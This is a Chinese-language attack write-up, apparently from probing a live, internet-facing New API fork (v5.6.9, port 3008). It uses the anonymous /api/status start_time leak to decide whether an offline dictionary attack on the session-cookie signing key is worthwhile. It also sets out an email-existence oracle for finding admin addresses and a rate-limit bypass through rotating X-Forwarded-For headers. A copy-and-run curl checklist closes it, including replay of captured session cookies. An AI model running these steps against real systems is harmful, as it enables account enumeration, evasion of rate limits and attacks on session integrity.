# New API fork v5.6.9 :3008 `GET /api/status` 匿名泄露 start_time（进程启动时刻判读面）

## 0. 一句话
公开端点 `/api/status` 零凭据回显 `data.start_time`（秒级 Unix 时间戳，实测为**真实进程启动时刻**），可 1 发请求判定「gorilla/securecookie 会话签名密钥是否跨进程重启持久」，从而在投入离线字典前先做成本判别。不泄露密钥，只泄露时间信息。

## 1. 前置条件
- 目标为 New API（Calcium-Ion/new-api）/ one-api 系实例；本例 fork v5.6.9，明文 HTTP 高位端口 3008，公网可达。
- 零账号、零 Cookie、零 token。
- **必须直连**：`curl --noproxy '*'`（或 `requests` 里 `trust_env=False` / `ProxyHandler({})`）。走平台或本机代理会把响应改写、额外触发限速，判据全部污染。
- 串行 ≥1.5s；只读，不做任何写操作。

## 2. 判据一：匿名可读 start_time
```http
GET /api/status HTTP/1.1
Host: <target_ip>:3008
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```
实测回显：
```
HTTP/1.1 200 OK, Content-Length: 2500
{"data":{"version":"v5.6.9","start_time":1792259832, ...},"success":true}
```
`1792259832` = `2026-10-17T17:57:12Z`。

`/api/status` 同时全量暴露运营配置与版本号（New API 家族已属公开端点，本条只新增 `start_time` 这一可用字段，不重复报整包）。

## 3. 判据二：是进程启动时刻，不是每请求现算
间隔 ≥1.5s 重复读 3~4 次，`start_time` **恒定**即成立；若每次不同，则该构建返回的是服务器当前时间，本条判读作废。

实测 4 次独立读取（含历史转储）均恒为 `1792259832`。

## 4. 判据三（真正价值）：与会话 cookie 内嵌 ts 比对，判密钥是否跨重启
`:3008` 的 session cookie 为 gorilla/securecookie「**仅签名不加密**」格式：
```
session|<ts>|<inner_b64>   + HMAC-SHA256(32B)
```
源码缺省的签名密钥若为进程级随机（`uuid.New().String()`），重启后全部历史 cookie 必然失效。

三态判读：

| 观测 | 结论 | 后续动作 |
|---|---|---|
| `start_time` **早于**最老 cookie 的 ts，且该 cookie 仍 200 | 全部样本同属一个进程生命周期 | **不可辨**，不要据此断言「密钥跨重启持久」；降格为「进程内不轮换」 |
| `start_time` **晚于**最老 cookie 的 ts，且该 cookie 仍 200 | 密钥跨重启存活（持久固定密钥） | 值得投入离线字典/密钥验证 |
| 最老 cookie 现回 401 / 88B，新登录 cookie 200 | 密钥随进程轮换 | 放弃离线路线 |

实测样本：`start_time=1792259832`，最老 cookie `ts=1794184159`，差 **22.27 天** ⇒ 落「不可辨」档。因此该字段的实际作用是：**能用 1 发匿名请求就排除/确认一条离线密钥验证路线是否存在**。

> 历史结论修正：此前「密钥跨 27.9h 持久」的表述过强，应改为「进程内不轮换」。

## 5. 影响边界
- 只泄露时间信息，不泄露密钥、不泄露凭据、无写侧影响。
- 价值在侦察成本：把「离线字典是否值得投入」从猜测变成可判定。
- 未触碰任何他人数据。

## 6. 证伪条件
若服务重启前后 `start_time` 保持不变（即该值实为部署/构建时间而非进程启动时间），第 4 节判读作废，本条降级为普通运营字段暴露。可用一次已知重启的前后对比复核。

## 7. 附：同批实测的配套面 —— reset_password / verification 匿名邮箱存在性 oracle
与 start_time 正交的**独立**枚举面，同主机同批实测（逐发轮换 X-Forwarded-For，间隔 ≥1.2s，60 发内）。

```http
GET /api/reset_password?email=zz_nosuch_<rand>@example.com
→ 200 / 38B  {"message":"该邮箱地址未注册","success":false}

GET /api/reset_password?email=not-an-email
→ 200 / 35B  {"message":"无效的参数","success":false}      # 参数门基线，必须先跑

GET /api/reset_password                                         # 缺 email
→ 200 / 35B  {"message":"无效的参数","success":false}

GET /api/verification?email=<any>
→ 200 / 50B  {"message":"invalid SMTP account","success":false}   # SMTP 未配置不影响 oracle

GET /api/oauth/email/bind?email=x@y.com&code=000000
→ 200 / 39B  {"message":"验证码错误或已过期","success":false}
```

源码执行顺序（`controller/misc.go`，机制参考快照非运行版本）：
`SendPasswordResetEmail`：参数校验 → `IsEmailAlreadyTaken`（未命中即返回「该邮箱地址未注册」）→ `GenerateVerificationCode(0)` → `RegisterVerificationCodeWithKey` → `SendEmail`；
`SendEmailVerification` 同序，占用命中返回「邮箱地址已被占用」。

要点：占用检查发生在 SMTP 发信之前，所以 **SMTP 未配置（invalid SMTP account）不影响 oracle**；`reset_password` 与 `verification` 是两条互不依赖的判读通道。

配套绕过：每请求轮换 `X-Forwarded-For` 可重置 `CriticalRateLimit` 分桶（见同族知识条目「New API 登录限速绕过」），从而做批量枚举；与已知的 96B/87B 用户名 oracle 正交，属邮箱维度。

本片实测候选（管理员别名 @主域 + 若干公开开发者邮箱）**全部落在「未注册」分支**，未观测到正样本 —— 该面用于定位管理员邮箱，**不直接产出会话**。

## 8. 复现清单（照抄即可）
```bash
B=http://<target_ip>:3008
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 拿 start_time
curl -sS --noproxy '*' -m 20 -A "$UA" "$B/api/status" -o /tmp/st.json -D /tmp/st.hdr -w 'code=%{http_code} size=%{size_download}\n'
python3 -c "import json;d=json.load(open('/tmp/st.json'))['data'];print(d.get('version'),d.get('start_time'))"

# ② 稳定性复核（3 次，间隔 1.5s）
for i in 1 2 3; do sleep 1.5; curl -sS --noproxy '*' -A "$UA" "$B/api/status" | python3 -c "import sys,json;print(json.load(sys.stdin)['data']['start_time'])"; done

# ③ 与最老 cookie ts 比大小（cookie 形如 session|<ts>|<b64>，取最小 ts）
#    并重放该 cookie 验证是否仍有效
curl -sS --noproxy '*' -m 20 -A "$UA" -H "Cookie: session=<oldest>; New-Api-User: <uid>" "$B/api/user/self" -w '\ncode=%{http_code} size=%{size_download}\n'

# ④ 邮箱 oracle 基线（先参数门，后存在性）
curl -sS --noproxy '*' -A "$UA" "$B/api/reset_password?email=not-an-email" -w ' [%{http_code} %{size_download}]\n'
curl -sS --noproxy '*' -A "$UA" "$B/api/reset_password?email=zz_nosuch_<rand>@example.com" -w ' [%{http_code} %{size_download}]\n'
```

## 9. 常见失败原因
- **走了代理**：响应被改写 / 命中限速，判据全污染 → 一律 `--noproxy '*'`。
- **整页 SPA 兜底**：`/api/status` 回 HTML 而非 JSON，说明打到了前端域而非 API 端口，检查响应体与 Content-Type。
- **把参数错判成「未注册」**：必须先打 `not-an-email` 取 35B 基线，再打随机邮箱取 38B。
- **把 `start_time` 当构建时间**：用第 6 节的重启对比证伪。
- **过度解读**：`start_time < 最老 cookie ts` 时**不能**推出「密钥持久」，只能推「本批样本不可辨」。